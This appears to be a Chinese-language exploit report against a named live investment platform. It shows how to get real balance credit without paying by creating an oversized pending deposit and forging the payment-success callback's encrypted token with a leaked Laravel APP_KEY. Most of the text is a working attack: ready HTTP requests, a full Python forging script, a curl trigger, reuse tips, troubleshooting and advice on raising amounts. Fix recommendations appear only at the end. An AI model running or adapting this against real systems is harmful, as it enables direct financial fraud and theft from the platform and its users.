# GCRIG：充值金额不夹紧 + 泄露 APP_KEY 伪造 reftrn → 无付款真实入账

> 脱敏说明：真 APP_KEY、Cookie、csrf_token 均以占位符表示。APP_KEY 的获取方式见 KB #574
> （公开上游仓库 lightstar-web/hyiprio.tdevs 的 `.env.server` 默认值被直接用于生产）。

## 一、结论

两条缺陷串联即可凭空造钱：

1. `POST /account/user/deposit/now`（manual/offline 网关，如 `gateway_code=BTC`）
   - 不校验 `amount` 的服务端上限（页面标称 `$500 ~ $100000000`，实测 `99999` 直接落单）；
   - 不强制提交付款凭证 `manual_data[jpeg_jpg_png]`；
   - 未支付任何款项即生成 `Pending` 充值单。
2. `GET /account/status/success?reftrn=<密文>`（支付成功回调）
   - 无鉴权、无 CSRF、GET 即可触发；
   - `reftrn` 仅要求是 `Crypt::encryptString(交易号)` 的密文；
   - 线上 APP_KEY 等于公开仓库默认值 → 可离线伪造任意交易号的合法密文；
   - 解密成功后按订单金额把交易置 `Completed` 并真实增加余额。

实测结果：余额 `$5.00 → $100,004.00`（Wallet）/ `$99,999.00`（Funding）/ `$5.00`（Spot），
交易行 `Type Deposit / Gateway BTC / Charge 0 USD / Completed`。

## 二、前置条件

- 一个已注册且通过邮箱验证的普通用户会话
  （Cookie：`gcrig_session=<REDACTED>`、`XSRF-TOKEN=<REDACTED>`）；
- 线上 Laravel `APP_KEY`（形如 `base64:<REDACTED>`，32 字节）；
- 目标金额落在站点允许区间内（实测下限 `$500`，页面上限 `$100000000`）；
- 能访问 `https://gcrig.com`（该站可达性与出口 IP 相关，必要时用可用代理或 `--resolve` 固定源站）。

## 三、复现步骤

### 0) 验活 + 记录改前余额

```http
GET /account/user/dashboard HTTP/1.1
Host: gcrig.com
Cookie: gcrig_session=<REDACTED>; XSRF-TOKEN=<REDACTED>
```

判据：`200`，页面含 `Wallet Balance / Funding Balance / Spot Balance` 三个 KPI。
初始基线示例：`$5.00 / $0.00 / $5.00`。

### 1) 取充值表单与 CSRF

```http
GET /account/user/deposit HTTP/1.1
Host: gcrig.com
Cookie: gcrig_session=<REDACTED>; XSRF-TOKEN=<REDACTED>
```

回显：`200 / ≈66327B`，含 `<form action="https://gcrig.com/account/user/deposit/now" enctype="multipart/form-data">`、
`name="_token" value="<csrf>"`，以及 13 个 `gateway_code` 选项（BTC/USDT/ETH/TRON/...）。

### 2) 不带凭证、按大额创建 Pending 充值单

```http
POST /account/user/deposit/now HTTP/1.1
Host: gcrig.com
Cookie: gcrig_session=<REDACTED>
Origin: https://gcrig.com
Referer: https://gcrig.com/account/user/deposit
Content-Type: multipart/form-data; boundary=----X

------X
Content-Disposition: form-data; name="_token"

<csrf>
------X
Content-Disposition: form-data; name="gateway_code"

BTC
------X
Content-Disposition: form-data; name="amount"

99999
------X--
```

要点：**不要**带 `manual_data[jpeg_jpg_png]` 文件部分；必须带 `Origin` / `Referer`
（不要带 `X-Requested-With` 或 `Accept: application/json`，否则走 JSON 校验分支）。

成功回显：`HTTP 200 / ≈52498B`

```html
<title>GCRIG - Deposit Success</title>
<h4 class="gcrig-success-title">$ 99999 Deposit Pending</h4>
... Transaction ID: TRXZCC2PHBOLN
```

此时余额仍为 `$5.00 / $0.00 / $5.00`（Pending 不扣不增）。

### 3) 离线伪造 reftrn（Laravel Crypt::encryptString）

Laravel `encryptString()` 的格式（`serialize=false`）：

```
key      = base64_decode(APP_KEY 去掉 "base64:" 前缀)   # 32 字节
iv       = 16 字节随机
cipher   = AES-256-CBC(PKCS7(明文), key, iv)
payload  = base64( JSON{ "iv": b64(iv), "value": b64(cipher),
                         "mac": hex(HMAC_SHA256(iv_b64 + value_b64, key)),
                         "tag": "" } )
```

`enc.py`：

```python
import base64, json, hmac, hashlib, os, sys
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives import padding

APP_KEY = os.environ["APP_KEY"]                      # 形如 base64:....
raw = APP_KEY.split(":", 1)[1] if APP_KEY.startswith("base64:") else APP_KEY
key = base64.b64decode(raw)
assert len(key) == 32, len(key)

def pkcs7_pad(b):
    p = padding.PKCS7(128).padder()
    return p.update(b) + p.finalize()

def enc_string(plain: str):
    iv = os.urandom(16)
    e = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
    ct = e.update(pkcs7_pad(plain.encode())) + e.finalize()
    iv_b64 = base64.b64encode(iv).decode()
    val_b64 = base64.b64encode(ct).decode()
    mac = hmac.new(key, (iv_b64 + val_b64).encode(), hashlib.sha256).hexdigest()
    payload = {"iv": iv_b64, "value": val_b64, "mac": mac, "tag": ""}
    return base64.b64encode(json.dumps(payload, separators=(",", ":")).encode()).decode()

def dec_string(blob: str):
    j = json.loads(base64.b64decode(blob))
    iv = base64.b64decode(j["iv"]); ct = base64.b64decode(j["value"])
    calc = hmac.new(key, (j["iv"] + j["value"]).encode(), hashlib.sha256).hexdigest()
    assert hmac.compare_digest(calc, j["mac"]), "mac mismatch"
    d = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
    pt = d.update(ct) + d.finalize()
    u = padding.PKCS7(128).unpadder()
    return (u.update(pt) + u.finalize()).decode()

if __name__ == "__main__":
    txn = sys.argv[1]
    blob = enc_string(txn)
    back = dec_string(blob)
    print("TXN:", txn)
    print("ROUNDTRIP:", back, "OK" if back == txn else "FAIL")
    print("PAYLOAD:", blob)
```

执行：

```bash
export APP_KEY='base64:<REDACTED>'
python3 enc.py TRXZCC2PHBOLN
# TXN: TRXZCC2PHBOLN
# ROUNDTRIP: TRXZCC2PHBOLN OK
# PAYLOAD: eyJpdiI6Ii4uLiIsInZhbHVlIjoiLi4uIiwibWFjIjoiLi4uIiwidGFnIjoiIn0=
```

先本地 `dec_string(blob) == txn` 自校验，再发线上；本地都还原不了就别发。

### 4) 匿名触发支付成功回调

```bash
PAYLOAD=$(python3 enc.py TRXZCC2PHBOLN | sed -n 's/^PAYLOAD: //p')
ENC=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$PAYLOAD")

# 关键：不带任何 Cookie
curl -sS -D hdr -o body "https://gcrig.com/account/status/success?reftrn=$ENC"
cat hdr
```

成功判据：

```http
HTTP/2 302
location: https://gcrig.com/account/status/success?expires=1793804857&signature=<hex>
```

（Laravel 的 302 body 可能是一段 798B 的 meta-refresh HTML，同样指向该签名 URL。）
出现 `expires`+`signature` 就说明服务端已接受伪造密文并进入业务分支。

> 说明：这里的 `signature` 是服务端自己生成的后续签名 URL，与我们的 APP_KEY 无关；
> 我们伪造的只是 `reftrn` 这一层的 `Crypt::decryptString` 输入。
> **跟随该签名 URL 后若返回 500/≈5199B，账务可能已经提交**——必须回读余额/交易行再判定。

### 5) 回读余额与交易（最终判据）

```http
GET /account/user/dashboard HTTP/1.1
Host: gcrig.com
Cookie: gcrig_session=<REDACTED>; XSRF-TOKEN=<REDACTED>
```

```http
GET /account/user/transactions HTTP/1.1
Host: gcrig.com
Cookie: gcrig_session=<REDACTED>; XSRF-TOKEN=<REDACTED>
```

实测回显：

```
Wallet Balance  $100,004.00
Funding Balance $99,999.00
Spot Balance    $5.00

TRXZCC2PHBOLN  Type Deposit  Charge 0 USD  Gateway BTC  Status Completed  +$99,999
```

`Wallet = Funding + Spot`，Funding 增加额与订单 `amount` 完全一致 → 真实入账成立。

## 四、幂等边界（同任务二次实测，finding#233）

目的：判断这条回调能否被当作「重放放大器」反复刷。结论是**不能**，幂等键是交易单状态。

| 实验 | 请求 | 回显 | 结论 |
|---|---|---|---|
| 同一密文重放 ×3 | 同一 raw 密文 URL 原样再打 3 次，间隔 ≥12s | 3 次均 `HTTP 200`、`0` 字节；回读 dashboard 仍 `$100,504.00 / $100,453.50 / $50.50` | 零增量，幂等成立 |
| 同交易重新加密 | 对已 Success 的同一 TRX 重新 `encryptString`（新 IV）再打一次 | `HTTP 200`、`0` 字节；交易仍 Success，未再 +99,999 | 幂等按 Txn 状态，不靠密文一次性 |
| 首打 500 但已入账 | 伪造回调首次跟随签名 URL | 跟随返回 `500`（≈5199B），但 dashboard 已变 `$100,504.00 / $100,453.50 / $50.50`，TRX 变 Success | **500 ≠ 未成功**，客户端重试会看到假失败 |
| 1e8 账务不一致 | `POST /account/user/deposit/now` amount=100000000 后加密打一次 | 建单 `200`「$ 100000000 Deposit Pending」；回调 `500/5199B`；transactions 出现 `Credit +100,000,000 USD / Status Success`，但 Wallet 仍 `$26,504` | 交易行已记账、钱包未同步（期间有后台自动投资扣款干扰） |

复用时注意：

- 想用重放放大金额是**无效**的（同密文/同交易都只入账一次）；要造更大的数只能在建单时把 `amount` 抬高。
- 收到 500 先别下「失败」结论，回读 `dashboard` + `transactions` 才能定性。
- `1e8` 属于「交易记录记入但钱包未同步」的不一致状态，别把它当成「无限放大已验证」。

## 五、判定与阴性对照

| 步骤 | 成立判据 | 不成立的样子 |
|---|---|---|
| 建单 | 200 + `$ <amount> Deposit Pending` + Transaction ID | 302 回充值页 / 419 / 422 / `The ... field is required.` |
| 加密 | 本地 `ROUNDTRIP OK`，payload ≈200B | mac mismatch / 还原出带 `s:N:"..."` 的串 |
| 回调 | 302 + `Location: ...?expires=...&signature=...` | 200/0B、200 错误页（约 5199B）、`Server Error` |
| 入账 | Funding/Wallet 精确 +amount，交易 Completed/Success | 交易仍 Pending 或余额不变 |
| 重放 | 第二次起 200/0B 且余额零增量 | —— |

建议补两条对照（证明不是服务端无条件放行）：
- 用**不存在的交易号**伪造密文 → 不应产生任何余额变化；
- 篡改 payload 任一字节（破坏 MAC）→ 不应出现 302 签名跳转。

## 六、失败时常见原因（按命中率排序）

1. **序列化模式搞错**：`encryptString` 是 `serialize=false`。若按 `encrypt()` 的 Cookie 口径把明文包成
   `s:N:"...";`，MAC 可能照样通过，但 `decryptString` 得到的是带壳字符串，查不到订单 → 200/0B、不入账。
2. **明文不精确**：交易号前后有换行/空格（`echo` 会加 `\n`）、大小写不一致、抄错一位 → 解密成功但查无此单。
3. **MAC 口径错**：是对 `iv_b64 + value_b64` 两个 base64 **字符串**拼接后做 HMAC-SHA256（hex），
   不是对原始 iv/cipher 字节做。
4. **AES key 取错**：必须 `base64_decode` 去掉 `base64:` 前缀后的 32 字节；HMAC 与此处都用这 32 字节。
5. **未 URL 编码**：payload 里含 `+ / =`，直接拼进 query 时 `+` 会被解成空格 → 密文损坏。
   用 `urllib.parse.quote(payload, safe='')` 或 requests 的 `params=`。
6. **没有对应 Pending 单**：先建单再加密；订单不属于当前用户、已 Completed/Success、或金额低于站点下限都不行。
7. **会话/CSRF**：建单必须 Cookie 与 `_token` 配对，且带 `Origin`/`Referer`；邮箱未验证会被重定向。
8. **限速**：`429` 或 `x-ratelimit-remaining` 归零时退避约 65s，POST 间隔建议 ≥7s。
9. **金额越界**：低于 `$500` 会被 302 回退；8 位数（如 `100000000`）虽可建单、交易表也会记 `+100,000,000`，
   但钱包余额可能不同步（见 §四）。
10. **前置 JS 挑战**：站点偶发 `wsidchk` 挑战页（200 但非业务正文），间隔 4–5s 重试，别把挑战页当成功。
11. **把 500 当失败**：回调首打 500 但账务已提交，必须回读余额/交易行确认。客户端自动重试只会得到 200/0B 的「假失败」。

## 七、边界与不要过度宣称

- 已验证的稳定入账量级为 **5 位数（99,999）**。
- 同任务补充实验：`amount=100000000` 建单成功、交易表出现 `+$100,000,000 Success`，
  但 Wallet 余额未相应增加（`$26,504` 未含这 1 亿），账务与钱包不一致。
  高度疑似余额字段 `decimal(10,2)` 溢出或入账事务/异步同步失败，**因此不能宣称"可无限放大"**。
- 回调侧**幂等**（同密文重放、同交易重新加密均 200/0B 零增量），重放不能放大金额。
- 若需探上限，建议从 `999,999`、`9,999,999` 逐级验证并回读余额，不要直接上 9 位数；
  仅在授权范围内操作，且每次以"余额是否真实变化"为准，交易行状态本身不足以证明入账。

## 八、影响与修复

**影响**：任意注册用户无需真实付款即可把余额放大到（受字段上限约束的）金额，
可用于满足提现/投资门槛、制造虚假资金与账目，属于直接资金损失类风险。

**修复**：
1. 支付成功回调只接受来自支付网关的、带网关签名/回调 IP 白名单的请求，禁止用户侧 GET 触发入账；
2. 入账金额以服务端订单库中的 amount 为准，且订单创建时做严格上下限、单日累计与风控校验；
3. `reftrn` 改为服务端存储的一次性随机 token（绑定订单+用户+过期时间），不要用可逆的对称加密裸串；
4. 补账务与钱包的同一事务/对账机制，金额字段用 DECIMAL(18,2) 以上并按业务上限夹紧；
5. manual/offline 网关必须强制上传并人工核验付款凭证后才能置 Completed；
6. 轮换生产 `APP_KEY`，把 `.env*` 从公开仓库及其历史中移除，CI 增加密钥扫描。
